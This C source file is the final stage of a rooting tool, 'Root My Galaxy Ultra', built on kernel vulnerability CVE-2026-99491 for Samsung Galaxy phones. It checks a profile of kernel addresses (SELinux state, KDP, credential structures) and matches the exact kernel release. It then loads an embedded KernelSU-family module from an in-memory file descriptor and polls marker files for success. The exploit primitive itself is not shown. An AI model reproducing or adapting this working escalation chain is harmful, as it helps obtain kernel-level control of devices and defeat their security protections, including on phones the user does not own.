/*
 * Root My Galaxy Ultra endgame for CVE-2026-99491.
 *
 * The exploit supplies the initial capability. This file deliberately keeps
 * RMGU's existing backend contract instead of adopting 1Root's OneSU module,
 * manager discovery, ko_patch, daemon installation or reboot behavior.
 *
 * ksu_materialize() is called before exploit_main() and is idempotent because
 * the upstream exploit calls it again after slide discovery. The escalated
 * child loads one of the five embedded DFRoot bridges. That bridge starts the
 * selected, hash-verified ksud staged by DfCatalog and reports through the
 * existing /dev/dfm0 and /dev/dfm1 markers.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/memfd.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/utsname.h>
#include <time.h>
#include <unistd.h>

#include "s26u_runtime.h"

struct s26u_profile g_prof;
int g_s26u_profile_ready;

#ifndef SYS_finit_module
#define SYS_finit_module 273
#endif
#ifndef SYS_init_module
#define SYS_init_module 105
#endif
#ifndef SYS_memfd_create
#define SYS_memfd_create 279
#endif

#define RMGU_SUCCESS_MARKER "/dev/dfm0"
#define RMGU_FAILURE_MARKER "/dev/dfm1"
/* Match DirtyFrag's short marker check. A missing marker is inconclusive:
 * the app verifies the confirmed module load through its native probe or su. */
#define RMGU_BRIDGE_WAIT_MS 5000L

struct rmgu_ko_image {
    const char *flavor;
    const unsigned char *start;
    const unsigned char *end;
};

extern const unsigned char rmgu_ko_kernelsu_start[], rmgu_ko_kernelsu_end[];
extern const unsigned char rmgu_ko_kernelsu_next_start[], rmgu_ko_kernelsu_next_end[];
extern const unsigned char rmgu_ko_resukisu_start[], rmgu_ko_resukisu_end[];
extern const unsigned char rmgu_ko_kowsu_start[], rmgu_ko_kowsu_end[];
extern const unsigned char rmgu_ko_sukisu_start[], rmgu_ko_sukisu_end[];
extern const unsigned char rmgu_ko_kernelsu_66_start[], rmgu_ko_kernelsu_66_end[];

static const struct rmgu_ko_image images[] = {
    { "kernelsu", rmgu_ko_kernelsu_start, rmgu_ko_kernelsu_end },
    { "kernelsu-next", rmgu_ko_kernelsu_next_start, rmgu_ko_kernelsu_next_end },
    { "resukisu", rmgu_ko_resukisu_start, rmgu_ko_resukisu_end },
    { "kowsu", rmgu_ko_kowsu_start, rmgu_ko_kowsu_end },
    { "sukisu", rmgu_ko_sukisu_start, rmgu_ko_sukisu_end },
};

/* Linux 6.6 android15-8 candidate (S26 FE). Only the staged diabl0w daemon
 * embeds an android15-6.6 KernelSU driver, so this series pairs only the
 * kernelsu flavor with the 6.6 DFRoot bridge. */
static const struct rmgu_ko_image bridge_66 = {
    "kernelsu", rmgu_ko_kernelsu_66_start, rmgu_ko_kernelsu_66_end,
};

static const struct rmgu_ko_image *selected;
static int materialized;

static long monotonic_ms(void)
{
    struct timespec ts;

    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000L + ts.tv_nsec / 1000000L;
}

static int file_exists(const char *path)
{
    return access(path, F_OK) == 0;
}

static int backend_live(void)
{
    static const char *const paths[] = {
        "/sys/module/kernelsu",
        "/sys/module/ksunext",
        "/sys/module/sukisu",
        "/sys/module/resukisu",
        "/sys/module/ksu",
    };
    size_t i;

    for (i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
        if (file_exists(paths[i]))
            return 1;
    }
    return 0;
}

static int valid_profile_layout(void)
{
    const unsigned long long addresses[] = {
        g_prof.site_slide_input,
        g_prof.site_cred,
        g_prof.site_paranoid,
        g_prof.addr_selinux_state,
        g_prof.addr_kptr_restrict,
        g_prof.addr_kdp_enable,
        g_prof.addr_creds_hash,
    };
    size_t i;

    for (i = 0; i < sizeof(addresses) / sizeof(addresses[0]); i++) {
        if (!addresses[i])
            return 0;
    }
    if (!g_prof.input_dev_req || g_prof.input_dev_alloc < g_prof.input_dev_req ||
        g_prof.input_dev_alloc > 65536ULL)
        return 0;
    if (!g_prof.cred_req || g_prof.cred_alloc < g_prof.cred_req ||
        g_prof.cred_alloc > 4096ULL)
        return 0;
    return g_prof.signal_struct_size > 0 && g_prof.signal_struct_size <= 8192ULL;
}

int ksu_materialize(void)
{
    struct utsname name;
    const char *profile_path;
    const char *flavor;
    size_t i;

    if (materialized)
        return 0;

    /* A missing profile must never fall back to the compiled "unknown"
     * offsets. The app stages and hashes this file before launching us. */
    profile_path = getenv("CVE99491_PROFILE");
    if (!profile_path || !*profile_path) {
        puts("[-] CVE99491_PROFILE is required; refusing compiled fallback offsets");
        return -1;
    }
    s26u_profile_init();
    if (!g_prof.release[0] || !valid_profile_layout()) {
        puts("[-] incomplete or invalid CVE-2026-99491 runtime profile");
        return -1;
    }
    if (uname(&name) != 0) {
        printf("[-] uname failed: errno=%d\n", errno);
        return -1;
    }
    if (strcmp(name.release, g_prof.release) != 0) {
        printf("[-] unsupported kernel release: %s\n", name.release);
        printf("[-] the selected profile is gated to %s\n", g_prof.release);
        return -1;
    }
    if (file_exists(RMGU_SUCCESS_MARKER) || file_exists(RMGU_FAILURE_MARKER)) {
        puts("[-] a DFRoot marker already exists in this boot; fully reboot first");
        return -1;
    }

    flavor = getenv("RMGU_FLAVOR");
    if (!flavor || !*flavor) {
        puts("[-] RMGU_FLAVOR is required");
        return -1;
    }
    if (strncmp(name.release, "6.12.", 5) == 0) {
        for (i = 0; i < sizeof(images) / sizeof(images[0]); i++) {
            if (strcmp(flavor, images[i].flavor) == 0) {
                selected = &images[i];
                break;
            }
        }
        if (!selected) {
            printf("[-] unknown RMGU backend: %s\n", flavor);
            return -1;
        }
    } else if (strncmp(name.release, "6.6.", 4) == 0) {
        if (strcmp(flavor, "kernelsu") != 0) {
            printf("[-] Linux 6.6 bridge candidate supports KernelSU only, not %s\n", flavor);
            return -1;
        }
        selected = &bridge_66;
    } else {
        printf("[-] no RMGU bridge series for kernel: %s\n", name.release);
        return -1;
    }
    if (selected->end <= selected->start) {
        puts("[-] embedded DFRoot bridge is empty");
        return -1;
    }

    printf("[rmgu] exact profile=%s backend=%s bridge=%zu bytes\n",
           name.release, selected->flavor,
           (size_t)(selected->end - selected->start));
    materialized = 1;
    return 0;
}

static int write_all(int fd, const unsigned char *data, size_t size)
{
    size_t done = 0;

    while (done < size) {
        ssize_t count = write(fd, data + done, size - done);

        if (count < 0 && errno == EINTR)
            continue;
        if (count <= 0)
            return -1;
        done += (size_t)count;
    }
    return 0;
}

int ksu_load_module_child(void)
{
    size_t size;
    int fd;
    int error;
    long rc;

    if (ksu_materialize() != 0 || !selected)
        return -1;
    size = (size_t)(selected->end - selected->start);

    /* memfd avoids the fixed OneSU patch path and leaves no KO in
     * /data/local/tmp. The bytes are RMGU's existing per-backend bridge. */
    fd = (int)syscall(SYS_memfd_create, "rmgu-dfroot", MFD_CLOEXEC);
    if (fd < 0) {
        printf("[rmgu] memfd_create failed: errno=%d\n", errno);
    } else {
        if (write_all(fd, selected->start, size) != 0) {
            printf("[rmgu] bridge memfd write failed: errno=%d\n", errno);
            close(fd);
            return -1;
        }
        errno = 0;
        rc = syscall(SYS_finit_module, fd, "", 0);
        error = errno;
        close(fd);
        printf("[rmgu] finit_module rc=%ld errno=%d\n", rc, error);
        /* dfroot_init intentionally returns ENODEV after starting the bridge
         * so the temporary module unloads. That is the successful contract. */
        if (rc == 0 || error == ENODEV)
            return 0;
    }

    /* Some kernels reject finit_module but accept the equivalent in-memory
     * syscall used by the DirtyFrag chain. */
    errno = 0;
    rc = syscall(SYS_init_module, selected->start, size, "");
    error = errno;
    printf("[rmgu] init_module rc=%ld errno=%d\n", rc, error);
    if (rc == 0 || error == ENODEV)
        return 0;
    return -1;
}

int ksu_finish(void)
{
    const long deadline = monotonic_ms() + RMGU_BRIDGE_WAIT_MS;

    while (monotonic_ms() < deadline) {
        if (file_exists(RMGU_FAILURE_MARKER)) {
            puts("[-] the selected RMGU daemon reported failure (dfm1)");
            return 1;
        }
        if (file_exists(RMGU_SUCCESS_MARKER)) {
            puts("[rmgu] selected daemon reported success (dfm0)");
            puts("ROOT DONE");
            return 0;
        }
        /* Keep the existing grant-free native-probe fallback in DfRunner. */
        if (backend_live()) {
            puts("[rmgu] backend is live without a marker; app verification continues");
            puts("ROOT DONE");
            return 0;
        }
        usleep(100000);
    }
    puts("[rmgu] no bridge markers after the short check; app verification continues");
    return 2;
}
